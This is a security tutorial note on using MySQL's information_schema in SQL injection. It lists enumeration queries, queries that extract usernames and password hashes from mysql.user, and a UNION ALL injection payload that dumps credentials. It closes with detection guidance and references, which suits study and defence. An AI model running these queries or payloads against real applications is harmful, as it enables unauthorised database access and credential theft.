# Using information_schema for SQL Injection

`information_schema` allows attackers to discover database organization without prior knowledge. Here’s how attackers leverage it:

## Common MySQL Enumeration Commands

- Login into mysql

```bash
mysql -u root -p
```

- Show all databases

```sql
show databases;
```

- Switch to a database (e.g. mysql)

```sql
use mysql;
```

- List tables in the current database

```sql
show tables;
```

- Get all users (for root access databases)

```sql
select * from user;
```

```sql
select user, authentication_string from user;
```

- Switch to information_schema database

```sql
use information_schema;
```

- List all tables in information_schema

```sql
select * from TABLES;
```

```sql
select TABLE_SCHEMA from TABLES;
```

```sql
select TABLE_SCHEMA from TABLES GROUP BY TABLE_SCHEMA;
```

- Switch to a custom/app database (example: armour_db)

```sql
use armour_db;
```



## Get All Database Names

```sql
select TABLE_SCHEMA from information_schema.TABLES;
```

```sql
select TABLE_SCHEMA from information_schema.TABLES GROUP BY TABLE_SCHEMA;
```

```sql
select TABLE_SCHEMA from information_schema.TABLES GROUP BY TABLE_SCHEMA LIMIT 0,1;
```

```sql
select TABLE_SCHEMA from information_schema.TABLES GROUP BY TABLE_SCHEMA LIMIT 1,1;
```

```sql
select TABLE_SCHEMA from information_schema.TABLES GROUP BY TABLE_SCHEMA LIMIT 2,1;
```

```sql
select TABLE_SCHEMA from information_schema.TABLES GROUP BY TABLE_SCHEMA LIMIT 3,1;
```

```sql
select TABLE_SCHEMA from information_schema.TABLES GROUP BY TABLE_SCHEMA LIMIT 4,1;
```

```sql
select TABLE_SCHEMA from information_schema.TABLES GROUP BY TABLE_SCHEMA LIMIT 5,1;
```

- Alternative: Get all database names at once

```sql
select group_concat(TABLE_SCHEMA) from information_schema.TABLES GROUP BY TABLE_SCHEMA;
```


## Get All Table Names

```sql
select TABLE_SCHEMA, TABLE_NAME from information_schema.TABLES;
```

```sql
select TABLE_SCHEMA, TABLE_NAME from information_schema.TABLES where TABLE_SCHEMA="mysql";
```

```sql
select TABLE_SCHEMA, TABLE_NAME from information_schema.TABLES where TABLE_SCHEMA="mysql" LIMIT 0,1;
```

```sql
select TABLE_SCHEMA, TABLE_NAME from information_schema.TABLES where TABLE_SCHEMA="mysql" LIMIT 1,1;
```

```sql
select TABLE_NAME from information_schema.TABLES where TABLE_SCHEMA="mysql" LIMIT 0,1;
```

```sql
select TABLE_NAME from information_schema.TABLES where TABLE_SCHEMA="mysql" LIMIT 30,1;
```

```sql
select TABLE_NAME from information_schema.COLUMNS where TABLE_SCHEMA="mysql" GROUP BY TABLE_NAME;
```

- Alternative: All tables as comma list

```sql
select group_concat(TABLE_NAME) from information_schema.TABLES where TABLE_SCHEMA="mysql";
```


## Get All Column Names

```sql
select TABLE_SCHEMA, TABLE_NAME, COLUMN_NAME from information_schema.COLUMNS where TABLE_SCHEMA="mysql" AND TABLE_NAME="columns_priv";
```

```sql
select TABLE_SCHEMA, TABLE_NAME, COLUMN_NAME from information_schema.COLUMNS where TABLE_SCHEMA="mysql" AND TABLE_NAME="user" LIMIT 1,1;
```

```sql
select TABLE_SCHEMA, TABLE_NAME, COLUMN_NAME from information_schema.COLUMNS where TABLE_SCHEMA="mysql" AND TABLE_NAME="user" LIMIT 40,1;
```

- Alternative: All columns in one list

```sql
select group_concat(COLUMN_NAME) from information_schema.COLUMNS where TABLE_SCHEMA="mysql" AND TABLE_NAME="user";
```


## Extract User Data

```sql
select User, authentication_string from mysql.user;
```

```sql
select User, authentication_string from mysql.user LIMIT 0,1;
```

```sql
select User from mysql.user LIMIT 1,1;
```

```sql
select group_concat(User) from mysql.user;
```

```sql
select group_concat(authentication_string) from mysql.user;
```

```sql
select group_concat(User), group_concat(authentication_string) from mysql.user;
```


## Enumerating Databases

- Attackers use these queries to list or enumerate the names of all databases:

```sql
SELECT TABLE_SCHEMA FROM information_schema.TABLES GROUP BY TABLE_SCHEMA;
```

```sql
SELECT GROUP_CONCAT(TABLE_SCHEMA) FROM information_schema.TABLES GROUP BY TABLE_SCHEMA;
```

- The first returns each database name individually.

- The second uses `GROUP_CONCAT` to get all database names in a single row .

## Enumerating Tables

- To find all table names in a particular database (e.g., `mysql`):

```sql
SELECT TABLE_NAME FROM information_schema.TABLES WHERE TABLE_SCHEMA='mysql';
```

```sql
SELECT GROUP_CONCAT(TABLE_NAME) FROM information_schema.TABLES WHERE TABLE_SCHEMA='mysql';
```

```sql
SELECT TABLE_NAME FROM information_schema.TABLES WHERE TABLE_SCHEMA='armour_db';
```

- The condition `WHERE TABLE_SCHEMA='mysql'` restricts the results to only the specified database.

- `GROUP_CONCAT` conveniently returns all table names in one result .

## Enumerating Columns

- Attackers identify column names in a specific table (e.g., `user` table in the `mysql` database):

```sql
SELECT COLUMN_NAME FROM information_schema.COLUMNS WHERE TABLE_SCHEMA='mysql' AND TABLE_NAME='user';
```

```sql
SELECT GROUP_CONCAT(COLUMN_NAME) FROM information_schema.COLUMNS WHERE TABLE_SCHEMA='mysql' AND TABLE_NAME='user';
```

```sql
SELECT COLUMN_NAME FROM information_schema.COLUMNS WHERE TABLE_SCHEMA='armour_db' AND TABLE_NAME='users';
```

- This is crucial for understanding which columns contain valuable data such as usernames or passwords .

## Extracting User Data

With knowledge of columns, attackers can extract user credentials:

```sql
SELECT User, authentication_string FROM mysql.user;
```

```sql
SELECT GROUP_CONCAT(User), GROUP_CONCAT(authentication_string) FROM mysql.user;
```

```sql
SELECT name,email FROM armour_db.users;
```

- These reveal all users and their password hashes (or authentication strings) .

## Example: SQL Injection via Union and information_schema

A practical SQLi payload to list users and hashes using `UNION ALL`:

```sql
?id=-1' UNION ALL SELECT GROUP_CONCAT(User), GROUP_CONCAT(authentication_string), 3, 4, 5 FROM mysql.user--
```

- The specific number of columns (here "3, 4, 5") must match the original query’s column count in the vulnerable application .

## Common Enumeration Queries

| Purpose | Example Query |
| :-- | :-- |
| List database names | `SELECT TABLE_SCHEMA FROM information_schema.TABLES GROUP BY TABLE_SCHEMA;` |
| List tables in a DB | `SELECT TABLE_NAME FROM information_schema.TABLES WHERE TABLE_SCHEMA='mysql';` |
| List columns in a table | `SELECT COLUMN_NAME FROM information_schema.COLUMNS WHERE TABLE_SCHEMA='mysql' AND TABLE_NAME='user';` |
| Extract usernames \& hashes | `SELECT User, authentication_string FROM mysql.user;` |
| All items as single row/value | `SELECT GROUP_CONCAT(TABLE_NAME) FROM information_schema.TABLES WHERE TABLE_SCHEMA='mysql';` |

**Note:** Exploiting `information_schema` is a fundamental step in SQL injection attacks, especially for privilege escalation or extracting sensitive data from a compromised server .The `information_schema` database is a critical resource for SQL attackers because it stores metadata about every other database, table, and column in MySQL. It enables enumeration of the database structure—essential for exploiting a SQL injection vulnerability.

## Detection

Catalogue enumeration is the step between finding an injection point and extracting anything useful — the attacker must learn table and column names before they can ask for data. That makes it an unusually good place to detect, because **applications do not query their own catalogue at runtime.**

- **Any `information_schema` access by the application's database user — the decisive rule.** The schema is fixed at deploy time; the application knows its own table names. Runtime queries against `information_schema.tables`, `information_schema.columns`, `information_schema.schemata`, or the equivalents (`sys.tables`, `pg_catalog`, `all_tables`) are enumeration. This is an exact-match rule with essentially no false positives, and it fires *before* any data is exfiltrated.

- **Grant the application no catalogue access at all.** Better than detecting it: a database user with rights only to the specific tables it uses cannot read the catalogue, and the attempt raises a permission error you can alert on. Denial and detection in one control.

- **`UNION SELECT` in the query log.** Enumeration is usually delivered via `UNION`, and the application's own queries almost never use one. Where query logging is available, `UNION` outside the known statement set is injection.

- **Column-count probing.** `UNION`-based extraction requires matching the column count, so it is preceded by `ORDER BY 1`, `ORDER BY 2`, `ORDER BY 3`… incrementing until an error. A sequence of ascending `ORDER BY` ordinals from one source, ending in a database error, is the reconnaissance signature — and it appears in error logs even without query logging.

- **`group_concat`, `CONCAT_WS` and `LIMIT` offsets walking upward.** Bulk extraction concatenates rows or walks them one at a time. Either produces a distinctive query shape and, at the HTTP tier, many near-identical requests differing only in an offset.

- **Database error-rate.** Column-count and type-mismatch probing generates errors before it succeeds. A rising SQL error rate on one endpoint precedes successful extraction and is your earliest warning.

> [!note]
> **What normal traffic looks like.** ORMs, migration tools and admin consoles *do* read the catalogue legitimately — but as a distinct database user, at deploy time, or from a known host. Scope the rule to the **application's runtime user** and the exception disappears; that scoping is also why this rule stays quiet in production.

## References

- [PortSwigger Web Security Academy — SQL injection](https://portswigger.net/web-security/sql-injection)
- [OWASP — SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [OWASP WSTG — 4.7.5 Testing for SQL Injection (WSTG-INPV-05)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection)
- [OWASP Cheat Sheet — SQL Injection Prevention](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [CWE-89 — Improper Neutralization of Special Elements used in an SQL Command](https://cwe.mitre.org/data/definitions/89.html)
- [OWASP Top 10:2021 — A03 Injection](https://owasp.org/Top10/A03_2021-Injection/)
- [MySQL Reference Manual — Information Schema](https://dev.mysql.com/doc/refman/8.4/en/information-schema.html)
- [PostgreSQL Documentation — The Information Schema](https://www.postgresql.org/docs/current/information-schema.html)
- [Microsoft Learn — System Information Schema Views (Transact-SQL)](https://learn.microsoft.com/en-us/sql/relational-databases/system-information-schema-views/system-information-schema-views-transact-sql)
- [PortSwigger Web Security Academy — Examining the database](https://portswigger.net/web-security/sql-injection/examining-the-database)

---

## Related
- [[Database-Enumeration]] — manual enumeration counterpart
- [[Error-based-Basic-Injection]] — schema leaked via errors
- [[Payloads-for-error-based-SQL-injection-to-extract-information]] — schema-extraction payloads
- [[Double-Query-Injection(DQI)]] — queries information_schema
- [[Dumping-Data-Injection]] — locate data before dumping
